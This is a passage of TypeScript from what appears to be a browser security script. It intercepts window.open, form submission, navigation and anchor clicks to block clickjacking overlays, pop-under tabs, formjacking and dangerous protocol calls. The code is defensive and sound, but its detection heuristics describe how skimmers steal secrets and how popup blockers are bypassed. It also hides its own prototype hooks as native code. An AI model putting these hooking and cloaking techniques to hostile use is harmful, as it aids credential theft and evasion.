    // 3. Invisible Glass-Pane <a> Overlay Stretched Over Video Player or Page
    //    Checked BEFORE synthetic-click guard so transparent trap overlays are ALWAYS disabled (`pointer-events: none`)!
    if (isActive('overlayHijack') && isCrossSiteLink && isTransparentGlassAnchor(anchor)) {
      ev.preventDefault();
      ev.stopImmediatePropagation();
      anchor.style.setProperty('pointer-events', 'none', 'important');
      emitSignal({
        type: 'CLICKJACKING_OVERLAY',
        score: 50,
        severity: 'medium',
        title: pick(
          cfg.locale,
          '已靜默移除播放器／頁面上的透明導流遮罩',
          'Silently disabled transparent external-link overlay over player/page'
        ),
        summary: pick(
          cfg.locale,
          '網頁在播放區域上方覆蓋了無文字的透明外部連結層，已自動停用以免誤開新分頁。',
          'Disabled a transparent external anchor stretched over the content area to prevent unwanted tabs.'
        ),
        technicalDetail: `Blocked & disabled transparent glass anchor to ${new SafeURL(currentAbsHref).hostname}`,
        actionTaken: 'blocked',
        silentUi: true
      });
      return;
    }

    // 4. Synthetic / Untrusted JS MouseEvent('click') on Cross-Site Link
    if (isActive('runtimeIsolation') && isCrossSiteLink && !ev.isTrusted) {
      ev.preventDefault();
      ev.stopImmediatePropagation();
      emitSignal({
        type: 'POPUNDER_HIJACK',
        score: 40,
        severity: 'medium',
        title: pick(
          cfg.locale,
          '已靜默攔截腳本偽造點擊開啟外部新分頁',
          'Silently blocked synthetic script click to external tab'
        ),
        summary: pick(
          cfg.locale,
          '網頁腳本透過合成點擊事件試圖自動開啟外部網站，已於背景擋下。',
          'Script dispatched a synthetic MouseEvent to open an external website. Blocked in background.'
        ),
        technicalDetail: `Blocked untrusted synthetic MouseEvent click to ${new SafeURL(currentAbsHref).hostname}`,
        actionTaken: 'blocked',
        silentUi: true
      });
      return;
    }

    if (isCrossSiteLink && ev.isTrusted) {
      lastClickedCrossSiteAnchor = true;
    }
  }, true);

  const MEDIA_CONTROL_HINT_REGEX =
    /\b(play|pause|mute|unmute|volume|fullscreen|seek|progress|vjs-|jw-|plyr|player|播放|暫停|靜音|全螢幕)\b/i;
  const STRUCTURAL_AUTH_OR_SHARE_URL_REGEX =
    /(?:[?&](?:client_id|redirect_uri|response_type|code_challenge|openid|oauth_token|scope)=|\/(?:oauth2?|authorize|signin|login|auth|sso|checkout|pay|payment|billing|sharer|share|intent|emap|ecmap|cvsmap|storemap|store[-_]?picker|linepay|ecpay|newebpay|maps?|invoice|receipt|tracking|calendar|support)\b)/i;

  // Distinguishes an intentional compact UI button / menu item (e.g. OAuth Login / Pay / Share / Open Link / CVS Store Picker)
  // from video-player controls or broad page layout containers
  function isCompactNonMediaInteractiveButton(target: Element | null): boolean {
    if (!target) return false;
    const btn = target.closest?.(
      'button, [role="button"], [role="menuitem"], [role="link"], [role="option"], [role="tab"], input[type="button"], input[type="submit"], summary'
    );
    if (!btn || btn.closest?.('a[href]')) return false;

    const descriptor = `${btn.id || ''} ${btn.className || ''} ${btn.getAttribute('aria-label') || ''} ${(btn.textContent || '').slice(0, 80)}`;
    if (MEDIA_CONTROL_HINT_REGEX.test(descriptor)) return false;

    // Exclude buttons containing a `<video>` or geometrically overlapping any `<video>` player
    // (without falsely rejecting checkout/OAuth buttons merely placed beside a sibling preview `<video>`!)
    if (btn.querySelector?.('video')) return false;
    const rect = btn.getBoundingClientRect();
    if (rect.width <= 0 || rect.height <= 0 || rect.width > 520 || rect.height > 140) return false;

    const videos = document.querySelectorAll?.('video');
    if (videos && videos.length > 0) {
      const cx = rect.left + rect.width * 0.5;
      const cy = rect.top + rect.height * 0.5;
      for (let i = 0; i < videos.length; i++) {
        const vr = videos[i].getBoundingClientRect();
        if (cx >= vr.left && cx <= vr.right && cy >= vr.top && cy <= vr.bottom) {
          return false;
        }
      }
    }
    return true;
  }

  function isStructuralAuthOrDialogPopup(absUrl: string, features?: string): boolean {
    if (STRUCTURAL_AUTH_OR_SHARE_URL_REGEX.test(absUrl)) return true;
    const featStr = features ? String(features) : '';
    return /\bwidth=\d+/i.test(featStr) && /\bheight=\d+/i.test(featStr) && localTabRiskScore === 0;
  }

  const origWindowOpen = window.open.bind(window);
  window.open = cloakAsNative(function (url?: string | URL, target?: string, features?: string): Window | null {
    const rawUrl = url ? String(url) : '';
    if (rawUrl && !checkFrameOrPopupRealmUrlAllowed(rawUrl, 'window.open')) {
      return null;
    }

    if (isActive('runtimeIsolation')) {
      if (rawUrl) {
        const badScheme = detectDangerousProtocol(rawUrl);
        if (badScheme) {
          emitSignal({
            type: 'DANGEROUS_PROTOCOL',
            score: 85,
            severity: 'high',
            title: pick(
              cfg.locale,
              `已阻斷高風險系統通訊協定喚醒（${badScheme}:）`,
              `Blocked High-Risk OS Protocol Invocation (${badScheme}:)`
            ),
            summary: pick(
              cfg.locale,
              '網頁腳本試圖自動呼叫危險的系統通訊協定，已立即攔截。',
              'Script attempted to automatically invoke a dangerous OS URI protocol and was blocked.'
            ),
            technicalDetail: `Blocked window.open dangerous URI: ${rawUrl.slice(0, 100)}`,
            actionTaken: 'blocked'
          });
          return null;
        }
      }

      // Navigating an already-mounted embedded `<iframe name="...">` in-page does not spawn a new browser tab/popup.
      if (target && !features && hasConnectedEmbeddedIframeByName(String(target))) {
        if (rawUrl && !checkOutboundRequest(rawUrl, 0, 'subresource')) {
          return null;
        }
        return origWindowOpen(url, target, features);
      }

      const absUrl = resolveUrlSafe(rawUrl);
      const now = SafeDateNow();
      if (now - windowOpenResetAt > 4000) {
        recentWindowOpenCount = 0;
        windowOpenResetAt = now;
      }
      recentWindowOpenCount++;

      const isCrossSite = Boolean(absUrl && !isSameSite(location.href, absUrl));
      const withinUserClick = lastClickWasTrusted && now - lastClickAt < 3500;
      const clickedVideoOrBody =
        Boolean(lastClickTarget) &&
        (lastClickTarget!.tagName === 'VIDEO' ||
          lastClickTarget!.tagName === 'BODY' ||
          lastClickTarget!.tagName === 'HTML');

      // Block Tab-Under setup: clicking directly on <video> or blank <body> must NEVER spawn cross-site tabs within that click gesture
      // (Requires BOTH `withinUserClick` AND `isCrossSite` so clicking blank <body> or pausing a <video> never blocks later or same-site popups!)
      if (withinUserClick && isCrossSite && clickedVideoOrBody) {
        emitSignal({
          type: 'POPUNDER_HIJACK',
          score: 40,
          severity: 'medium',
          title: pick(
            cfg.locale,
            '已靜默攔截點擊播放區觸發的分頁綁架（Tab-Under）',
            'Silently blocked Tab-Under hijack on video/page click'
          ),
          summary: pick(
            cfg.locale,
            '點擊影片或空白處時網頁試圖暗中開新分頁以進行跳轉綁架，已於背景擋下。',
            'Clicking the video player or page background attempted to spawn a Tab-Under redirect and was blocked.'
          ),
          technicalDetail: `Blocked video/body click Tab-Under window.open`,
          actionTaken: 'blocked',
          silentUi: true
        });
        return null;
      }

      const clickedCompactUiControl =
        withinUserClick &&
        recentWindowOpenCount === 1 &&
        isCompactNonMediaInteractiveButton(lastClickTarget);

      // Keep `window.opener` intact ONLY for structural OAuth/OIDC/payment/sized dialog popups (`postMessage` callback),
      // while allowing single user-initiated React `<button>` / menu external tab opens with automatic `noopener` isolation!
      const isIntentionalButtonDialog =
        clickedCompactUiControl && isStructuralAuthOrDialogPopup(absUrl, features);
      const isIntentionalSingleButtonTabOpen =
        clickedCompactUiControl && localTabRiskScore < 50;

      // Block parasitic cross-site popups/new-tabs when user neither clicked a cross-site link nor an intentional UI button
      if (
        isCrossSite &&
        !isIntentionalButtonDialog &&
        !isIntentionalSingleButtonTabOpen &&
        (!withinUserClick || !lastClickedCrossSiteAnchor || recentWindowOpenCount >= 2)
      ) {
        emitSignal({
          type: 'POPUNDER_HIJACK',
          score: 40,
          severity: 'medium',
          title: pick(
            cfg.locale,
            '已靜默攔截非預期跨站彈出視窗／新分頁',
            'Silently blocked parasitic cross-site popup / new tab'
          ),
          summary: pick(
            cfg.locale,
            '網頁在您操作站內功能時試圖順便開啟外部第三方網站，已於背景自動擋下。',
            'Website attempted to spawn an external third-party popup/tab during on-site interaction. Blocked.'
          ),
          technicalDetail: `Silently blocked parasitic window.open to ${new SafeURL(absUrl).hostname}`,
          actionTaken: 'blocked',
          silentUi: true
        });
        return null;
      }

      // Preserve `window.opener` & return WindowProxy handle for legitimate OAuth/OIDC/Dialog popups (`postMessage` callback),
      // while enforcing `noopener` tabnabbing isolation on generic unsized cross-site `_blank` tabs!
      if (isCrossSite && !isIntentionalButtonDialog) {
        const featStr = features ? String(features) : '';
        const safeFeatures = /\bnoopener\b/i.test(featStr)
          ? featStr
          : featStr
            ? `${featStr},noopener`
            : 'noopener';
        return origWindowOpen(url, target, safeFeatures);
      }
    }
    return origWindowOpen(url, target, features);
  }, 'open');

  // Magecart Formjacking (`form.action` / `submitter.formAction` Action-Swap) & Programmatic Form Guard
  // (`formInitialAction` WeakMap is hoisted above `isElementAttributeAllowed` for unified attribute handling)

  function snapshotFormAction(el: Element | null): void {
    if (!el) return;
    let form: HTMLFormElement | null = null;
    if (typeof HTMLFormElement !== 'undefined' && el instanceof HTMLFormElement) {
      form = el;
    } else if ('form' in el && (el as HTMLInputElement | HTMLButtonElement).form) {
      form = (el as HTMLInputElement | HTMLButtonElement).form;
    } else {
      form = (el.closest?.('form') as HTMLFormElement | null) || null;
    }
    if (!form || formInitialAction.has(form)) return;
    const raw = form.getAttribute('action') || form.action || '';
    const resolved = raw ? resolveUrlSafe(raw) : location.href;
    if (resolved) formInitialAction.set(form, resolved);
  }

  // Close Page-Load Magecart Formjacking Race Condition:
  // Snapshot the form's original server-rendered action BEFORE any early `DOMContentLoaded` script mutates
  // `form.action`, `button.formAction`, `input.formAction`, or `setAttribute('action' | 'formaction', ...)`!
  function hookPreMutationFormSnapshot<T extends Element>(proto: T | undefined, prop: 'action' | 'formAction'): void {
    if (!proto) return;
    const desc = Object.getOwnPropertyDescriptor(proto, prop);
    if (!desc || typeof desc.set !== 'function') return;
    const origSet = desc.set;
    try {
      Object.defineProperty(proto, prop, {
        configurable: true,
        enumerable: desc.enumerable,
        get: desc.get,
        set: cloakAsNative(function (this: T, val: string): void {
          snapshotFormAction(this);
          origSet.call(this, val);
        }, `set ${prop}`)
      });
    } catch {
      // Ignore
    }
  }

  if (typeof HTMLFormElement !== 'undefined') hookPreMutationFormSnapshot(HTMLFormElement.prototype, 'action');
  if (typeof HTMLButtonElement !== 'undefined') hookPreMutationFormSnapshot(HTMLButtonElement.prototype, 'formAction');
  if (typeof HTMLInputElement !== 'undefined') hookPreMutationFormSnapshot(HTMLInputElement.prototype, 'formAction');

  // `setAttribute('action' | 'formaction', ...)` is handled inside the unified `isElementAttributeAllowed` wrapper above.

  window.addEventListener(
    'focusin',
    (ev) => {
      if (ev.target instanceof Element) snapshotFormAction(ev.target);
    },
    true
  );
  window.addEventListener(
    'pointerover',
    (ev) => {
      if (ev.target instanceof Element) snapshotFormAction(ev.target);
    },
    true
  );

  function formHasPopulatedUserSensitiveField(form: HTMLFormElement): boolean {
    const elemColl = form.elements;
    const controls =
      elemColl && typeof elemColl.length === 'number' && elemColl.length > 0
        ? elemColl
        : form.querySelectorAll?.('input, textarea');
    if (!controls) return false;
    for (let i = 0; i < controls.length; i++) {
      const ctrl = controls[i];
      if (isTextControlElement(ctrl) && isSensitiveFieldMetadata(extractFieldMeta(ctrl)) && isPopulatedSensitiveInput(ctrl)) {
        return true;
      }
    }
    return false;
  }

  function validateFormDestinationAllowed(
    form: HTMLFormElement,
    sourceLabel: string,
    submitter?: HTMLElement | null
  ): boolean {
    const rawAction =
      submitter?.getAttribute?.('formaction') || form.getAttribute?.('action') || form.action || '';
    if (!rawAction) return true;

    if (isActive('runtimeIsolation')) {
      const badScheme = detectDangerousProtocol(rawAction);
      if (badScheme) {
        emitSignal({
          type: 'DANGEROUS_PROTOCOL',
          score: 85,
          severity: 'high',
          title: pick(
            cfg.locale,
            `已阻斷表單送出至高風險系統協定（${badScheme}:）`,
            `Blocked Form Submission to High-Risk OS Protocol (${badScheme}:)`
          ),
          summary: pick(
            cfg.locale,
            '網頁表單試圖透過 action 喚醒本機系統協定，已立即攔截。',
            'Form attempted to invoke a local OS protocol via action/formaction. Blocked.'
          ),
          technicalDetail: `Blocked ${sourceLabel} dangerous scheme: ${badScheme}:`,
          actionTaken: 'blocked'
        });
        return false;
      }
    }

    const actionAbs = resolveUrlSafe(rawAction);
    if (!actionAbs || isSameSite(location.href, actionAbs)) return true;

    // Formjacking Action-Swap Defense:
    // A form containing a populated user-editable sensitive field (password / CVC / OTP / card — never `type="hidden"` SAML/3DS tokens!)
    // initially pointed to a same-site destination and was mutated to a cross-site third-party domain!
    if (isActive('skimmerGuard') && formHasPopulatedUserSensitiveField(form)) {
      const initialAbs = formInitialAction.get(form);
      const wasInitiallySameSite = initialAbs ? isSameSite(location.href, initialAbs) : false;
      if (wasInitiallySameSite || isSecretExfilWindowActive()) {
        if (initialAbs && wasInitiallySameSite) {
          try {
            origSetAttribute.call(form, 'action', initialAbs);
            if (submitter?.hasAttribute?.('formaction')) {
              submitter.removeAttribute('formaction');
            }
          } catch {
            // Ignore
          }
        }
        emitSignal({
          type: 'SKIMMER_EXFIL',
          score: 92,
          severity: 'high',
          title: pick(
            cfg.locale,
            '已阻斷敏感表單送出位址遭跨站竄改（Formjacking 劫持）',
            'Blocked Cross-Site Formjacking Action Tampering'
          ),
          summary: pick(
            cfg.locale,
            '包含密碼或付款欄位的表單送出目標遭腳本暗中改為外部第三方網域，已攔截送出並保護您的資料。',
            'A form containing populated password/payment fields had its destination hijacked to an external domain. Submission blocked.'
          ),
          technicalDetail: `Blocked cross-site formjacking (${sourceLabel}) to ${new SafeURL(actionAbs).hostname}`,
          actionTaken: 'blocked'
        });
        return false;
      }
    }
    return true;
  }

  window.addEventListener(
    'submit',
    (ev: Event) => {
      const form = ev.target;
      if (typeof HTMLFormElement !== 'undefined' && form instanceof HTMLFormElement) {
        const sub = (ev as SubmitEvent).submitter || null;
        if (!validateFormDestinationAllowed(form, 'submit-event', sub)) {
          ev.preventDefault();
          ev.stopImmediatePropagation();
        }
      }
    },
    true
  );

  function computeZeroPlaintextFormValueBytes(form: HTMLFormElement): number {
    let total = 0;
    const controls = form.elements;
    if (!controls || typeof controls.length !== 'number') return 0;
    for (let i = 0; i < Math.min(controls.length, 64); i++) {
      const ctrl = controls[i] as HTMLInputElement | HTMLTextAreaElement | HTMLSelectElement;
      if (!ctrl || !('name' in ctrl) || !ctrl.name) continue;
      if (isTextControlElement(ctrl) && isSensitiveFieldMetadata(extractFieldMeta(ctrl))) {
        if (isPopulatedSensitiveInput(ctrl)) total += 32;
        continue;
      }
      if ('value' in ctrl && typeof ctrl.value === 'string') {
        total += ctrl.value.length;
      }
    }
    return total;
  }

  // Block programmatic form.submit() / form.requestSubmit() used as a stealth cross-site exfil / new-tab / redirect bypass
  function isProgrammaticCrossSiteFormAllowed(
    form: HTMLFormElement,
    methodName: 'submit' | 'requestSubmit',
    submitter?: HTMLElement | null
  ): boolean {
    if (!validateFormDestinationAllowed(form, `form.${methodName}()`, submitter)) {
      return false;
    }
    const rawAction =
      submitter?.getAttribute?.('formaction') || form.getAttribute?.('action') || form.action || '';
    const actionAbs = resolveUrlSafe(rawAction);
    const method = (
      submitter?.getAttribute?.('formmethod') ||
      form.getAttribute?.('method') ||
      form.method ||
      'GET'
    ).toUpperCase();
    const rawTarget = (
      submitter?.getAttribute?.('formtarget') ||
      form.getAttribute?.('target') ||
      form.target ||
      ''
    ).trim();
    const target = rawTarget.toLowerCase();
    const embeddedTargetFrame = findConnectedEmbeddedIframeByName(rawTarget);
    const loadsInsideEmbeddedChildFrame =
      embeddedTargetFrame !== null ||
      (window !== window.top && (target === '' || target === '_self'));

    if (actionAbs && !isSameSite(location.href, actionAbs)) {
      const formPayloadBytes = computeZeroPlaintextFormValueBytes(form);
      let namedInputCount = 0;
      const controls = form.elements;
      if (controls && typeof controls.length === 'number') {
        for (let i = 0; i < Math.min(controls.length, 32); i++) {
          const c = controls[i] as { name?: string } | undefined;
          if (c && c.name) namedInputCount++;
        }
      }
      const looksLikeSingleParamSecretDump =
        isSecretExfilWindowActive() && namedInputCount === 1 && formPayloadBytes >= 12;
      const isBenignWidgetFrameInit =
        method === 'GET' &&
        embeddedTargetFrame !== null &&
        !formHasPopulatedUserSensitiveField(form) &&
        !looksLikeSingleParamSecretDump &&
        isBenignInteractiveWidgetIframeLoad(embeddedTargetFrame, actionAbs);
      if (!isBenignWidgetFrameInit) {
        if (!checkOutboundRequest(actionAbs, formPayloadBytes, 'http')) {
          return false;
        }
      }
    }
    if (!isActive('runtimeIsolation')) return true;
    const now = SafeDateNow();
    const clickedInsideForm =
      Boolean(lastClickTarget?.closest('form')) ||
      Boolean(submitter && lastClickTarget && (lastClickTarget === submitter || submitter.contains(lastClickTarget)));
    const userClickedIntentionalButton =
      lastClickWasTrusted &&
      now - lastClickAt < 3500 &&
      localTabRiskScore < 50 &&
      isCompactNonMediaInteractiveButton(lastClickTarget);
    if (
      actionAbs &&
      !isSameSite(location.href, actionAbs) &&
      !clickedInsideForm &&
      !userClickedIntentionalButton &&
      !loadsInsideEmbeddedChildFrame &&
      (target === '_blank' || method === 'GET')
    ) {
      emitSignal({
        type: 'POPUNDER_HIJACK',
        score: 45,
        severity: 'medium',
        title: pick(
          cfg.locale,
          '已靜默攔截隱藏表單跨站跳轉／開新分頁',
          'Silently blocked hidden form cross-site redirect / tab'
        ),
        summary: pick(
          cfg.locale,
          '網頁腳本試圖透過隱藏表單自動跳轉或開啟外部第三方網站，已於背景擋下。',
          'Script attempted to submit a hidden cross-site form to open an external website. Blocked.'
        ),
        technicalDetail: `Blocked programmatic cross-site form.${methodName}() to ${new SafeURL(actionAbs).hostname}`,
        actionTaken: 'blocked',
        silentUi: true
      });
      return false;
    }
    return true;
  }

  const origFormSubmit = HTMLFormElement.prototype.submit;
  HTMLFormElement.prototype.submit = cloakAsNative(function (this: HTMLFormElement): void {
    if (!isProgrammaticCrossSiteFormAllowed(this, 'submit')) return;
    return origFormSubmit.call(this);
  }, 'submit');

  const origFormRequestSubmit = HTMLFormElement.prototype.requestSubmit;
  if (typeof origFormRequestSubmit === 'function') {
    HTMLFormElement.prototype.requestSubmit = cloakAsNative(function (
      this: HTMLFormElement,
      submitter?: HTMLElement | null
    ): void {
      if (!isProgrammaticCrossSiteFormAllowed(this, 'requestSubmit', submitter)) return;
      return submitter !== undefined ? origFormRequestSubmit.call(this, submitter) : origFormRequestSubmit.call(this);
    }, 'requestSubmit');
  }

  // Chromium Navigation API (`window.navigation.navigate`) Guard:
  // Blocks dangerous OS protocols, post-secret-read URL exfiltration, and video/body Tab-Under redirects
  // while 100% preserving same-site SPA routing & intentional OAuth/checkout navigations.
  const winNav = safeProp<{ navigate?: (url: string, options?: unknown) => unknown }>(window, 'navigation');
  if (winNav && typeof winNav.navigate === 'function') {
    const navProto = Object.getPrototypeOf(winNav) as { navigate?: (url: string, options?: unknown) => unknown } | null;
    const targetObj = navProto && typeof navProto.navigate === 'function' ? navProto : winNav;
    const origNavigate = targetObj.navigate!;
    const makeRejectedNavResult = (msg: string) => {
      const err = new DOMException(msg, 'SecurityError');
      const p = Promise.reject(err);
      p.catch(() => {});
      return { committed: p, finished: p };
    };
    try {
      targetObj.navigate = cloakAsNative(function (this: unknown, url: string, options?: unknown): unknown {
        const rawUrl = String(url ?? '');
        if (rawUrl) {
          if (isActive('runtimeIsolation')) {
            const badScheme = detectDangerousProtocol(rawUrl);
            if (badScheme) {
              emitSignal({
                type: 'DANGEROUS_PROTOCOL',
                score: 85,
                severity: 'high',
                title: pick(
                  cfg.locale,
                  `已阻斷 Navigation API 呼叫高風險系統協定（${badScheme}:）`,
                  `Blocked Navigation API High-Risk OS Protocol (${badScheme}:)`
                ),
                summary: pick(
                  cfg.locale,
                  '網頁腳本試圖透過 navigation.navigate() 喚醒本機系統協定，已立即攔截。',
                  'Script attempted to invoke a local OS protocol via navigation.navigate(). Blocked.'
                ),
                technicalDetail: `Blocked navigation.navigate(${badScheme}:)`,
                actionTaken: 'blocked'
              });
              return makeRejectedNavResult('Blocked by Basalt Protocol Guard');
            }
          }

          if (!checkOutboundRequest(rawUrl, 0, 'subresource')) {
            return makeRejectedNavResult('Blocked by Basalt Outbound Guard');
          }

          if (isActive('runtimeIsolation')) {
            const absUrl = resolveUrlSafe(rawUrl);
            const now = SafeDateNow();
            const isCrossSite = Boolean(absUrl && !isSameSite(location.href, absUrl));
            const clickedVideoOrBody =
              now - lastClickAt < 1500 &&
              Boolean(lastClickTarget) &&
              (lastClickTarget!.tagName === 'VIDEO' ||
                lastClickTarget!.tagName === 'BODY' ||
                lastClickTarget!.tagName === 'HTML');
            if (isCrossSite && clickedVideoOrBody) {
              emitSignal({
                type: 'POPUNDER_HIJACK',
                score: 45,
                severity: 'medium',
                title: pick(
                  cfg.locale,
                  '已靜默攔截點擊播放區觸發的 Navigation API 跨站跳轉',
                  'Silently blocked video/body Tab-Under via Navigation API'
                ),
                summary: pick(
                  cfg.locale,
                  '點擊播放區或背景時網頁試圖透過 navigation.navigate() 強制跨站導頁，已擋下。',
                  'Clicking video/background attempted a cross-site navigation.navigate() redirect. Blocked.'
                ),
                technicalDetail: `Blocked Tab-Under navigation.navigate to ${new SafeURL(absUrl).hostname}`,
                actionTaken: 'blocked',
                silentUi: true
              });
              return makeRejectedNavResult('Blocked by Basalt Runtime Isolation');
            }
          }
        }
        return options !== undefined ? origNavigate.call(this, url, options) : origNavigate.call(this, url);
      }, 'navigate');
    } catch {
      // Ignore
    }
  }

  const origAnchorClick = HTMLAnchorElement.prototype.click;
  HTMLAnchorElement.prototype.click = cloakAsNative(function (this: HTMLAnchorElement): void {
    const href = this.getAttribute('href') || this.href || '';
    if (isActive('runtimeIsolation')) {
      const badScheme = detectDangerousProtocol(href);
      if (badScheme) {
        emitSignal({
          type: 'DANGEROUS_PROTOCOL',
          score: 85,
          severity: 'high',
          title: pick(
            cfg.locale,
            `已阻斷腳本自動呼叫高風險系統協定（${badScheme}:）`,
            `Blocked Script Invocation of High-Risk OS Protocol (${badScheme}:)`
          ),
          summary: pick(
            cfg.locale,
            '網頁腳本試圖自動觸發本機系統協定，已立即攔截。',
            'Script attempted to programmatically trigger a local OS URI protocol and was blocked.'
          ),
          technicalDetail: `Blocked programmatic anchor.click() on ${href.slice(0, 100)}`,
          actionTaken: 'blocked'
        });
        return;
      }

      // Block synthetic programmatic <a target="_blank" href="https://external.xyz">.click() pop-under bypass,
      // while allowing user-initiated same-tab signed cloud downloads (S3/GCS/Drive) & payment/SSO redirects!
      const absHref = resolveUrlSafe(href);
      if (
        (absHref.startsWith('http://') || absHref.startsWith('https://')) &&
        !isSameSite(location.href, absHref) &&
        !this.hasAttribute('download')
      ) {
        const rawAnchorTarget = (this.getAttribute('target') || this.target || '').trim();
        const anchorTarget = rawAnchorTarget.toLowerCase();
        const loadsInsideEmbeddedChildFrame =
          hasConnectedEmbeddedIframeByName(rawAnchorTarget) ||
          (window !== window.top && (anchorTarget === '' || anchorTarget === '_self'));
        const opensNewWindow =
          !loadsInsideEmbeddedChildFrame &&
          anchorTarget !== '' &&
          anchorTarget !== '_self' &&
          anchorTarget !== '_top' &&
          anchorTarget !== '_parent';
        const now = SafeDateNow();
        const userClickedIntentionalButton =
          lastClickWasTrusted &&
          now - lastClickAt < 3500 &&
          localTabRiskScore < 50 &&
          isCompactNonMediaInteractiveButton(lastClickTarget);
        const allowUserOrEmbeddedAction =
          loadsInsideEmbeddedChildFrame ||
          userClickedIntentionalButton ||
          (!opensNewWindow && STRUCTURAL_AUTH_OR_SHARE_URL_REGEX.test(absHref));

        if (!allowUserOrEmbeddedAction) {
          emitSignal({
            type: 'POPUNDER_HIJACK',
            score: 45,
            severity: 'medium',
            title: pick(
              cfg.locale,
              '已靜默攔截腳本自動點擊開啟外部新分頁',
              'Silently blocked programmatic anchor.click() to external tab'
            ),
            summary: pick(
              cfg.locale,
              '網頁腳本建立隱藏外部連結並自動觸發點擊（常見於繞過彈窗封鎖的廣告腳本），已於背景擋下。',
              'Script created a hidden external link and triggered .click() to bypass popup blockers. Blocked.'
            ),
            technicalDetail: `Blocked programmatic HTMLAnchorElement.click() to ${new SafeURL(absHref).hostname}`,
            actionTaken: 'blocked',
            silentUi: true
          });
          return;
        }
      }
    }
    if (cfg.enabled && !cfg.trustedSite && (href.startsWith('blob:') || href.startsWith('data:'))) {
      const dlName = (this.getAttribute('download') || '').trim();
      const isBenignSingleDataExport =
        dlName.length > 0 &&
        !dlName.includes('\u202E') &&
        dlName.split('.').filter(Boolean).length === 2 &&
        /\.(png|jpe?g|webp|gif|bmp|ico|svg|csv|tsv|json|txt|md|pdf|xlsx?|docx?|pptx?|ics|vcf|srt|vtt|xml|ya?ml|mp3|wav|ogg|mp4|webm)$/i.test(
          dlName
        );

      if (!isBenignSingleDataExport) {
        const safeLabel = dlName || 'unnamed-blob';
        emitSignal({
          type: 'BLOB_OR_SCRIPT_DOWNLOAD',
          score: 10,
          severity: 'low',
          title: pick(
            cfg.locale,
            '背景記錄：腳本透過記憶體合成觸發下載',
            'Logged: In-memory Blob download triggered by script'
          ),
          summary: pick(
            cfg.locale,
            `網頁腳本正透過 Blob URL 觸發下載（${safeLabel}），已交由下載把關檢查。`,
            `Script triggered an in-memory Blob download (${safeLabel}), forwarded to Download Gate.`
          ),
          technicalDetail: `Programmatic anchor.click() on ${href.slice(0, 32)} download="${safeLabel}"`,
          actionTaken: 'recorded',
          silentUi: true
        });
      }
    }
    return origAnchorClick.call(this);
  }, 'click');

  // =========================================================================
  // 5. Anti-Bypass Hardening: Prevent Synchronous `about:blank` / `srcdoc`
  //    Clean-Window Hook Extraction via `contentWindow`, `contentDocument.defaultView`,
  //    `<object>.contentWindow`, OR `window.frames[i]` right after DOM insertion!
  // =========================================================================
  const patchedWindows = new WeakSet<Window>();

  function patchSameOriginChildWindow(childWin: Window | null): Window | null {
    if (!childWin || patchedWindows.has(childWin)) return childWin;
    try {
      const cw = childWin as Window & typeof globalThis;
      // Touching cw.fetch throws SecurityError if cross-origin, which we safely ignore
      if (typeof cw.fetch === 'function') {
        patchedWindows.add(childWin);
        if (sharedCloakedToString && cw.Function?.prototype) {
          try {
            Object.defineProperty(cw.Function.prototype, 'toString', {
              configurable: true,
              writable: true,
              enumerable: false,
              value: sharedCloakedToString
            });
          } catch {
            // Ignore frozen child Function.prototype
          }
        }
        cw.fetch = window.fetch;
        if (cw.Request && window.Request) cw.Request = window.Request;
        cw.open = window.open;
        const cwAny = cw as unknown as Record<string, unknown>;
        if (winNetAny.fetchLater) cwAny.fetchLater = winNetAny.fetchLater;
        if (winNetAny.WebTransport) cwAny.WebTransport = winNetAny.WebTransport;
        if (cw.FontFace && window.FontFace) cw.FontFace = window.FontFace;
        if (cw.FormData) cw.FormData = window.FormData;
        if (cw.Worker && window.Worker) cw.Worker = window.Worker;
        if (cw.SharedWorker && window.SharedWorker) cw.SharedWorker = window.SharedWorker;
        if (cw.RTCPeerConnection && window.RTCPeerConnection) cw.RTCPeerConnection = window.RTCPeerConnection;
        if (cw.EventSource && window.EventSource) cw.EventSource = window.EventSource;
        if (cw.Storage && Storage.prototype.getItem) {
          cw.Storage.prototype.getItem = Storage.prototype.getItem;
          cw.Storage.prototype.setItem = Storage.prototype.setItem;
        }
        if (cw.WebSocket) cw.WebSocket = window.WebSocket;
        if (cw.XMLHttpRequest) {
          cw.XMLHttpRequest.prototype.open = XMLHttpRequest.prototype.open;
          cw.XMLHttpRequest.prototype.send = XMLHttpRequest.prototype.send;
        }
        if (cw.navigator?.sendBeacon && navigator.sendBeacon) {
          cw.navigator.sendBeacon = navigator.sendBeacon;
        }
        if (cw.navigator?.clipboard && navigator.clipboard) {
          cw.navigator.clipboard.writeText = navigator.clipboard.writeText;
          cw.navigator.clipboard.write = navigator.clipboard.write;
          cw.navigator.clipboard.readText = navigator.clipboard.readText;
          if (navigator.clipboard.read) cw.navigator.clipboard.read = navigator.clipboard.read;
        }
      }
    } catch {
      // Cross-origin frame — isolated by browser Same-Origin Policy
    }
    return childWin;
  }

  const cwDesc = Object.getOwnPropertyDescriptor(HTMLIFrameElement.prototype, 'contentWindow');
  const rawIframeCwGet = cwDesc?.get;
  if (cwDesc && typeof rawIframeCwGet === 'function') {
    try {
      Object.defineProperty(HTMLIFrameElement.prototype, 'contentWindow', {
        configurable: true,
        enumerable: cwDesc.enumerable,
        get: cloakAsNative(function (this: HTMLIFrameElement): Window | null {
          const win = rawIframeCwGet.call(this);
          return patchSameOriginChildWindow(win);
        }, 'get contentWindow')
      });
    } catch {
      // Ignore
    }
  }

  const cdDesc = Object.getOwnPropertyDescriptor(HTMLIFrameElement.prototype, 'contentDocument');
  if (cdDesc && typeof cdDesc.get === 'function') {
    const rawCdGet = cdDesc.get;
    try {
      Object.defineProperty(HTMLIFrameElement.prototype, 'contentDocument', {
        configurable: true,
        enumerable: cdDesc.enumerable,
        get: cloakAsNative(function (this: HTMLIFrameElement): Document | null {
          const doc = rawCdGet.call(this);
          if (doc?.defaultView) patchSameOriginChildWindow(doc.defaultView);
          return doc;
        }, 'get contentDocument')
      });
    } catch {
      // Ignore
    }
  }

  if (typeof HTMLObjectElement !== 'undefined') {
    const objCwDesc = Object.getOwnPropertyDescriptor(HTMLObjectElement.prototype, 'contentWindow');
    if (objCwDesc && typeof objCwDesc.get === 'function') {
      const rawObjCw = objCwDesc.get;
      try {
        Object.defineProperty(HTMLObjectElement.prototype, 'contentWindow', {
          configurable: true,
          enumerable: objCwDesc.enumerable,
          get: cloakAsNative(function (this: HTMLObjectElement): Window | null {
            return patchSameOriginChildWindow(rawObjCw.call(this));
          }, 'get contentWindow')
        });
      } catch {
        // Ignore
      }
    }
  }

